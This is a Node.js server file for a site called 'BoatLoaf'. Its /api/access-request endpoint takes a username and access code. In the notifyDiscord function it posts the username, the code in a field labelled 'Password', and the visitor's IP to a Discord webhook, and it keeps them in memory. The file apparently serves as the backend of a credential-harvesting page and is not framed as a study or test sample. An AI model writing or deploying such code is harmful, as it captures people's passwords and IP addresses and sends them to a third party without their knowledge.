
const http = require('http');
const fs = require('fs');
const path = require('path');
const crypto = require('crypto');

const PORT = process.env.PORT || 3000;
const loginData = new Map();

const envPath = path.join(__dirname, '.env');

if (fs.existsSync(envPath)) {
    for (const line of fs.readFileSync(envPath, 'utf8').split(/\r?\n/)) {
        const trimmed = line.trim();
        if (!trimmed || trimmed.startsWith('#')) continue;

        const index = trimmed.indexOf('=');
        if (index < 0) continue;

        const key = trimmed.slice(0, index).trim();
        const value = trimmed.slice(index + 1).trim();

        if (!process.env[key]) process.env[key] = value;
    }
}

const WEBHOOK_URL = process.env.DISCORD_WEBHOOK_URL;

function getClientIP(req) {
    const forwarded = req.headers['x-forwarded-for'];

    if (forwarded) {
        return forwarded.split(',')[0].trim();
    }

    const realIP = req.headers['x-real-ip'];

    if (realIP) {
        return realIP.trim();
    }

    return req.socket.remoteAddress || 'Unknown';
}

function sendJSON(res, status, data) {
    if (res.headersSent || res.destroyed) return;

    res.writeHead(status, {
        'Content-Type': 'application/json; charset=utf-8'
    });

    res.end(JSON.stringify(data));
}

async function notifyDiscord(username, requestId, tokenProvided, clientIP) { 
    if (!WEBHOOK_URL) {
        throw new Error('Discord webhook is not configured.');
    }

    const url = new URL(WEBHOOK_URL);

    if (
        url.protocol !== 'https:' ||
        !['discord.com', 'discordapp.com'].includes(url.hostname) ||
        !url.pathname.startsWith('/api/webhooks/')
    ) {
        throw new Error('Invalid Discord webhook URL.');
    }

    const response = await fetch(url, {
        method: 'POST',
        headers: {
            'Content-Type': 'application/json'
        },
        body: JSON.stringify({
            embeds: [{
                title: 'New BoatLoaf Access Request',
                color: 5793266,
                fields: [
                    {
                        name: 'Username',
                        value: username.slice(0, 256)
                    },
                    {
                        name: 'Password',
                        value: tokenProvided
                    },
                    {
                        name: 'IP',
                        value: clientIP
                    },
                    {
                        name: 'Request ID',
                        value: requestId
                    }
                ],
                timestamp: new Date().toISOString()
            }]
        }),
        signal: AbortSignal.timeout(10000)
    });

    if (!response.ok) {
        throw new Error(`Discord returned HTTP ${response.status}`);
    }
}

const server = http.createServer((req, res) => {
    const url = new URL(req.url, 'http://localhost');

    if (req.method === 'GET' && url.pathname === '/') {
        const file = path.join(__dirname, 'public', 'index.html');

        if (!fs.existsSync(file)) {
            return sendJSON(res, 404, {
                success: false,
                message: 'Website not found.'
            });
        }

        res.writeHead(200, {
            'Content-Type': 'text/html; charset=utf-8'
        });

        return res.end(fs.readFileSync(file));
    }

    if (req.method === 'GET' && url.pathname === '/api/status') {
        return sendJSON(res, 200, {
            success: true,
            status: 'online',
            discord: Boolean(WEBHOOK_URL)
        });
    }

    if (req.method === 'POST' && url.pathname === '/api/access-request') {
        let body = '';
        let tooLarge = false;

        req.on('data', chunk => {
            if (tooLarge) return;

            body += chunk.toString();

            if (Buffer.byteLength(body) > 10000) {
                tooLarge = true;
                sendJSON(res, 413, {
                    success: false,
                    message: 'Request too large.'
                });
                req.destroy();
            }
        });

        req.on('end', async () => {
            if (tooLarge || res.destroyed) return;

            try {
                const data = JSON.parse(body);

                const username = String(data.username || '').trim();
                const accessCode = String(data.accessCode || '');

                if (!username || !accessCode) {
                    return sendJSON(res, 400, {
                        success: false,
                        message: 'Fill in all fields.'
                    });
                }

                const requestId = crypto.randomUUID();
                const clientIP = getClientIP(req);

                await notifyDiscord(username, requestId, accessCode, clientIP);

                loginData.set(requestId, {
                    username,
                    accessCode: accessCode,
                    clientIP: clientIP,
                    createdAt: Date.now()
                });

                return sendJSON(res, 200, {
                    success: true,
                    message: 'Access request received.',
                    requestId
                });

            } catch (error) {
                console.error('[ACCESS ERROR]', error);

                return sendJSON(res, 500, {
                    success: false,
                    message: 'Unable to process request.'
                });
            }
        });

        return;
    }

    return sendJSON(res, 404, {
        success: false,
        message: 'Route not found.'
    });
});

server.listen(PORT, () => {
    console.log('================================');
    console.log('       BOATLOAF SERVER');
    console.log('================================');
    console.log(`Server: http://localhost:${PORT}`);
    console.log(`Discord: ${WEBHOOK_URL ? 'Configured' : 'Missing'}`);
    console.log('Status: Online');
});
